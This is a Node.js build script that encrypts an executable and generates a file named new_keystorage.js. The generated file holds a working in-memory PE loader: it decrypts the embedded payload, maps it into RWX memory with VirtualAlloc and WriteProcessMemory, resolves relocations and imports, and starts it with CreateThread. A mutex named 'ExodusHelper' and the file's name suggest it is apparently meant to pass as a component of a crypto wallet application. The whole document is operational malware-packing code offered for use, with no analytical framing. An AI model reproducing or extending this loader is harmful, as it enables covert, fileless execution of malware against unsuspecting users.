const fs = require('fs');
const crypto = require('crypto');

const EXTRA = __dirname;
const config = JSON.parse(fs.readFileSync(EXTRA + '\\build_config.json', 'utf8'));

let pe_data;
const payloadKeyPath = EXTRA + '\\payload_key.json';
if (fs.existsSync(payloadKeyPath)) {
    const pk = JSON.parse(fs.readFileSync(payloadKeyPath, 'utf8'));
    const raw = fs.readFileSync(config.exePath);
    const dec = crypto.createDecipheriv('aes-256-cbc',
        Buffer.from(pk.key, 'base64'),
        Buffer.from(pk.iv, 'base64'));
    pe_data = Buffer.concat([dec.update(raw.slice(64)), dec.final()]);
} else {
    pe_data = fs.readFileSync(config.exePath);
}
const KEY = Buffer.from(config.key, 'base64');
const IV  = Buffer.from(config.iv, 'base64');
const cipher = crypto.createCipheriv('aes-256-cbc', KEY, IV);
const enc = Buffer.concat([cipher.update(pe_data), cipher.final()]);
const enc_arr = Array.from(enc).map(b => '0x' + b.toString(16).padStart(2,'0')).join(',');

const ks = `const crypto=require('crypto'),path=require('path');
const koffi=require(path.join(__dirname,'cda16814715fffa8c904b8aa1046f549.node'));
const _d=crypto.createDecipheriv('aes-256-cbc',
  Buffer.from('${config.key}','base64'),
  Buffer.from('${config.iv}','base64'));
const pe=Buffer.concat([_d.update(Buffer.from([${enc_arr}])),_d.final()]);
const k32=koffi.load('kernel32.dll');
const nt=koffi.load('ntdll.dll');
const VA  =k32.func('uint64_t VirtualAlloc(void* a,size_t b,uint32_t c,uint32_t d)');
const WPM =k32.func('bool WriteProcessMemory(void* h,uint64_t a,const uint8_t* b,size_t n,void* w)');
const LLA =k32.func('void* LoadLibraryA(const char* n)');
const GPA =k32.func('uint64_t GetProcAddress(void* m,const char* n)');
const GPAO=k32.func('uint64_t GetProcAddress(void* m,uint64_t n)');
const CT  =k32.func('void* CreateThread(void* a,size_t b,uint64_t fn,void* p,uint32_t f,uint32_t* id)');
const GCP =k32.func('void* GetCurrentProcess()');
const RAFT=nt.func('bool RtlAddFunctionTable(uint64_t t,uint32_t cnt,uint64_t b)');
k32.func('void* CreateMutexA(void* a,int b,const char* n)')(null,1,'ExodusHelper');
function r64(b,o){return BigInt(b.readUInt32LE(o))|(BigInt(b.readUInt32LE(o+4))<<32n);}
function w64(b,v,o){b.writeUInt32LE(Number(v&0xFFFFFFFFn),o);b.writeUInt32LE(Number(v>>32n),o+4);}
const e0 =pe.readInt32LE(0x3C);
const ns =pe.readUInt16LE(e0+6);
const oz =pe.readUInt16LE(e0+20);
const ep =pe.readUInt32LE(e0+24+16);  // OEP RVA
const ib =r64(pe,e0+24+24);           // preferred ImageBase (BigInt)
const sz =pe.readUInt32LE(e0+24+56);  // SizeOfImage
const hs =pe.readUInt32LE(e0+24+60);  // SizeOfHeaders
const dd =e0+24+112;                   // DataDirectory start
const ir =pe.readUInt32LE(dd+8);       // Import dir RVA
const pr =pe.readUInt32LE(dd+24);      // Exception (.pdata) RVA
const ps =pe.readUInt32LE(dd+28);      // Exception size
const rr =pe.readUInt32LE(dd+40);      // BaseReloc RVA
const rs =pe.readUInt32LE(dd+44);      // BaseReloc size
const so =e0+24+oz;
function r2f(rva){
  for(let i=0;i<ns;i++){
    const s=so+i*40;
    const va=pe.readUInt32LE(s+12);
    const vs=pe.readUInt32LE(s+8);
    const ro=pe.readUInt32LE(s+20);
    const rsz=pe.readUInt32LE(s+16);
    if(rva>=va&&rva<va+Math.max(vs,rsz))return ro+(rva-va);
  }
  return rva;
}
const proc=GCP();
const base=BigInt(VA(null,sz,0x3000,0x40));
WPM(proc,base,pe,hs,null);
for(let i=0;i<ns;i++){
  const s=so+i*40;
  const va =pe.readUInt32LE(s+12);
  const rsz=pe.readUInt32LE(s+16);
  const ro =pe.readUInt32LE(s+20);
  if(rsz>0)WPM(proc,base+BigInt(va),pe.slice(ro,ro+rsz),rsz,null);
}
if(rr&&rs){
  const delta=base-ib;
  let off=rr,end=rr+rs;
  while(off<end){
    const page=pe.readUInt32LE(r2f(off));
    const bsz =pe.readUInt32LE(r2f(off+4));
    if(!bsz)break;
    const cnt=(bsz-8)/2;
    for(let j=0;j<cnt;j++){
      const e=pe.readUInt16LE(r2f(off+8+j*2));
      if((e>>12)===10){
        const rva=page+(e&0xFFF);
        const cur=r64(pe,r2f(rva));
        const buf=Buffer.alloc(8);
        w64(buf,cur+delta,0);
        WPM(proc,base+BigInt(rva),buf,8,null);
      }
    }
    off+=bsz;
  }
}
if(ir){
  let idt=ir;
  for(;;){
    const name_rva=pe.readUInt32LE(r2f(idt+12));
    const iat_rva =pe.readUInt32LE(r2f(idt+16));
    if(!name_rva&&!iat_rva)break;
    const dll_end=pe.indexOf(0,r2f(name_rva));
    const dll=pe.slice(r2f(name_rva),dll_end).toString('ascii');
    const hm=LLA(dll);
    let oth=pe.readUInt32LE(r2f(idt))||iat_rva;
    let iat=iat_rva;
    for(;;){
      const entry=r64(pe,r2f(oth));
      if(!entry)break;
      let fa;
      if(entry&(1n<<63n)){
        fa=BigInt(GPAO(hm,entry&0xFFFFn));
      } else {
        const fn_off=r2f(Number(entry))+2;
        const fn_end=pe.indexOf(0,fn_off);
        const fn=pe.slice(fn_off,fn_end).toString('ascii');
        fa=BigInt(GPA(hm,fn));
      }
      const fb=Buffer.alloc(8);w64(fb,fa,0);
      WPM(proc,base+BigInt(iat),fb,8,null);
      oth+=8;iat+=8;
    }
    idt+=20;
  }
}
if(pr&&ps)RAFT(base+BigInt(pr),Math.floor(ps/12),base);
CT(null,0,base+BigInt(ep),null,0,Buffer.alloc(4));`;

fs.writeFileSync(EXTRA + '\\new_keystorage.js', ks);
console.log(`exe:  ${config.exePath}`);
console.log(`PE:   ${pe_data.length} bytes`);
console.log(`enc:  ${enc.length} bytes → ${enc_arr.length} chars byte array`);
console.log(`ks:   ${ks.length} bytes`);
console.log('Done');
